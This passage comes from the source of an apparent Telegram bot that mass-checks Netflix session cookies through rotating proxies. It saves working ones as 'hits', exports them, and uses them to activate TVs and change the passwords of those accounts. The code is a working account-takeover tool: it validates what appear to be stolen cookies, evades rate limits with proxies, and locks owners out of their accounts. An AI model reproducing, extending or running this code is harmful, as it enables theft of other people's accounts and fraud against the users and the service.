    hid = int(q.data.split(":")[1])
    hit = ST.get_hit(hid)
    if not hit:
        await q.answer("Hit expired", show_alert=True)
        return
    ST.flows[uid] = {
        "type": "pw",
        "step": "await_old",
        "hit": hit,
        "old": None,
        "new": None,
    }
    await q.edit_message_text(
        f"🔐 Password change for <code>{esc(hit.email)}</code>\n\n"
        "Send the <b>current password</b>.\n"
        "<i>Your message will be deleted after reading.</i>\n\n"
        "Send /cancel to abort.",
        parse_mode=ParseMode.HTML,
    )


async def _run_pw(update, ctx, hit, old, new):
    msg = await update.effective_message.reply_text(
        "⏳ <b>Changing password…</b>", parse_mode=ParseMode.HTML
    )
    parsed = auto_parse_cookies(hit.cookie)
    nfid = parsed.get("NetflixId", "")
    if not nfid:
        await msg.edit_text("❌ Could not extract NetflixId from cookie.")
        return
    proxy = ST.proxy_pool.get() if ST.proxy_pool.has else None
    success, message = await asyncio.to_thread(
        change_password, nfid, old, new, proxy
    )
    if success:
        await msg.edit_text(
            f"✅ <b>Success!</b>\n{esc(message)}",
            parse_mode=ParseMode.HTML,
        )
    else:
        await msg.edit_text(
            f"❌ <b>Failed</b>\n{esc(message)}",
            parse_mode=ParseMode.HTML,
        )

# ============================================================
# ==================== MENU DISPATCHER =======================
# ============================================================

async def menu_check(update, ctx):
    await update.effective_message.reply_text(
        "🍿 <b>Start a Check</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "Send:\n"
        "• 📁 <b>.txt / .json / .zip file</b>\n"
        "• 📋 <b>Cookie</b> — paste directly\n"
        "• 💬 <b>Reply</b> with <code>/check</code>\n\n"
        "<b>Current settings</b>\n"
        f"👥 Workers: <b>{ST.default_threads}</b>\n"
        f"🔄 Retries: <b>{ST.default_retries}</b>\n"
        f"🌐 Proxies: <b>{len(ST.proxy_pool) or 'direct'}</b>",
        parse_mode=ParseMode.HTML,
    )


async def menu_proxies(update, ctx):
    alive = ST.proxy_pool.get_alive_proxies()
    lines = [
        "🌐 <b>Proxies</b>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        "",
    ]
    if alive:
        lines.append(
            f"📊 <b>{len(alive)}</b> alive / {ST.proxy_pool.initial_total} loaded"
        )
        lines.append(f"🚫 {ST.proxy_pool.killed_count} killed")
        lines.append("")
        lines.append("<b>Active</b>")
        for p in alive[:10]:
            lines.append(f"• <code>{esc(p)}</code>")
        if len(alive) > 10:
            lines.append(f"<i>… {len(alive) - 10} more</i>")
    else:
        lines.append("⚠️ <b>No proxies configured</b>")
        lines.append("All checks will go direct.")
    lines.extend(
        [
            "",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━",
            "<b>Commands</b>",
            "<code>/proxies add &lt;list&gt;</code> — reply to file",
            "<code>/proxies test</code> — retest",
            "<code>/proxies clear</code> — remove all",
        ]
    )
    await update.effective_message.reply_text(
        "\n".join(lines), parse_mode=ParseMode.HTML
    )


async def menu_settings(update, ctx):
    await update.effective_message.reply_text(
        "⚙️ <b>Settings</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"👥 <b>Workers</b>: {ST.default_threads}\n"
        f"    <i>Max: {MAX_THREADS}</i>\n"
        f"🔄 <b>Retries</b>: {ST.default_retries}\n"
        f"📦 <b>Max cookies/job</b>: {MAX_COOKIES_PER_JOB}\n\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "<b>Commands</b>\n"
        "<code>/threads N</code> — set workers\n"
        "<code>/retries N</code> — set retries\n"
        "<code>/clearhits</code> — clear hit DB",
        parse_mode=ParseMode.HTML,
    )


async def handle_menu_button(update, ctx, text: str):
    if text == MENU_CHECK:
        await menu_check(update, ctx)
    elif text == MENU_PROXIES:
        await menu_proxies(update, ctx)
    elif text == MENU_SETTINGS:
        await menu_settings(update, ctx)
    elif text == MENU_STATUS:
        await cmd_status(update, ctx)
    elif text == MENU_HITS:
        await cmd_hits(update, ctx)
    elif text == MENU_EXPORT:
        await cmd_export(update, ctx)
    elif text == MENU_TV:
        await cmd_tv(update, ctx)
    elif text == MENU_PASSWORD:
        await cmd_password(update, ctx)
    elif text == MENU_HELP:
        await cmd_start(update, ctx)

# ============================================================
# ==================== GENERIC HANDLERS ======================
# ============================================================

@restricted
async def handle_document(update, ctx):
    msg = update.effective_message
    uid = update.effective_user.id
    if uid in ST.flows:
        return
    text = await extract_text(msg)
    if not text:
        await msg.reply_text(
            "❌ Unsupported or empty file.\n"
            "Send <code>.txt</code>, <code>.json</code>, or <code>.zip</code> (under 50 MB).",
            parse_mode=ParseMode.HTML,
        )
        return
    cookies = parse_cookie_input(text)
    if not cookies:
        await msg.reply_text("❌ No cookies found in that file.")
        return
    await launch_job(update, ctx, cookies)


@restricted
async def handle_text(update, ctx):
    msg = update.effective_message
    uid = update.effective_user.id
    text = (msg.text or "").strip()

    if not text:
        return

    # 1. Menu buttons
    if text in MENU_BUTTONS:
        if uid in ST.flows:
            ST.flows.pop(uid, None)
            with contextlib.suppress(TelegramError):
                await msg.reply_text(
                    "⚡ Flow cancelled — switching to menu.",
                    parse_mode=ParseMode.HTML,
                )
        await handle_menu_button(update, ctx, text)
        return

    # 2. Active flow
    flow = ST.flows.get(uid)
    if flow:
        if flow["type"] == "tv" and flow["step"] == "await_code":
            code = re.sub(r"\D", "", text)[:12]
            if not code:
                await msg.reply_text(
                    "❌ Send digits only (e.g. <code>12345678</code>).",
                    parse_mode=ParseMode.HTML,
                )
                return
            ST.flows.pop(uid, None)
            await _run_tv(update, ctx, flow["hits"], code)
            return

        if flow["type"] == "pw":
            if flow["step"] == "await_old":
                flow["old"] = text
                flow["step"] = "await_new"
                with contextlib.suppress(TelegramError):
                    await msg.delete()
                await update.effective_chat.send_message(
                    "Now send the <b>new password</b>.\n"
                    "<i>Your message will be deleted after reading.</i>\n\n"
                    "Send /cancel to abort.",
                    parse_mode=ParseMode.HTML,
                )
                return
            if flow["step"] == "await_new":
                flow["new"] = text
                with contextlib.suppress(TelegramError):
                    await msg.delete()
                ST.flows.pop(uid, None)
                await _run_pw(update, ctx, flow["hit"], flow["old"], text)
                return

    # 3. Cookie input
    looks_like_cookie = (
        "NetflixId=" in text
        or "nfvdid=" in text
        or "|NetflixId" in text
        or '"NetflixId"' in text
        or '"netflixid"' in text.lower()
    )
    if looks_like_cookie:
        cookies = parse_cookie_input(text)
        await launch_job(update, ctx, cookies)


async def on_error(update, ctx):
    log.exception("Unhandled error", exc_info=ctx.error)

# ============================================================
# ==================== BOOTSTRAP =============================
# ============================================================

async def post_init(app):
    init_db(DB_PATH)
    loop = asyncio.get_running_loop()
    loop.set_default_executor(
        ThreadPoolExecutor(
            max_workers=MAX_THREADS, thread_name_prefix="chk"
        )
    )
    await app.bot.set_my_commands(
        [
            ("start", "🏠 Main menu"),
            ("check", "🍿 Start a check"),
            ("proxies", "🌐 Manage proxies"),
            ("status", "📊 Job status"),
            ("stop", "🛑 Stop job"),
            ("hits", "🏆 Recent hits"),
            ("export", "📥 Download hits ZIP"),
            ("tv", "📺 TV activation"),
            ("password", "🔐 Change password"),
            ("threads", "👥 Set workers"),
            ("retries", "🔄 Set retries"),
            ("clearhits", "🧹 Clear hits DB"),
            ("cancel", "❌ Cancel active flow"),
            ("id", "👤 Your ID"),
        ]
    )
    if ALLOWED_USER_IDS:
        log.info(
            "Restricted mode. allowlist=%s", sorted(ALLOWED_USER_IDS)
        )
    else:
        log.info("🔓 OPEN MODE — all users allowed")


def main():
    if not TOKEN:
        raise SystemExit("TELEGRAM_BOT_TOKEN not set")

    app = (
        ApplicationBuilder()
        .token(TOKEN)
        .concurrent_updates(True)
        .post_init(post_init)
        .build()
    )

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("id", cmd_id))
    app.add_handler(CommandHandler("check", cmd_check))
    app.add_handler(CommandHandler("status", cmd_status))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CommandHandler("threads", cmd_threads))
    app.add_handler(CommandHandler("retries", cmd_retries))
    app.add_handler(CommandHandler("proxies", cmd_proxies))
    app.add_handler(CommandHandler("proxy", cmd_proxies))
    app.add_handler(CommandHandler("hits", cmd_hits))
    app.add_handler(CommandHandler("export", cmd_export))
    app.add_handler(CommandHandler("clearhits", cmd_clearhits))
    app.add_handler(CommandHandler("tv", cmd_tv))
    app.add_handler(CommandHandler("password", cmd_password))

    app.add_handler(CallbackQueryHandler(on_hit_action, pattern=r"^h:"))
    app.add_handler(
        CallbackQueryHandler(on_tv_pick, pattern=r"^tvpick:")
    )
    app.add_handler(
        CallbackQueryHandler(on_pw_pick, pattern=r"^pwpick:")
    )

    app.add_handler(
        MessageHandler(filters.Document.ALL, handle_document)
    )
    app.add_handler(
        MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text)
    )
    app.add_error_handler(on_error)

    log.info("Starting polling…")
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
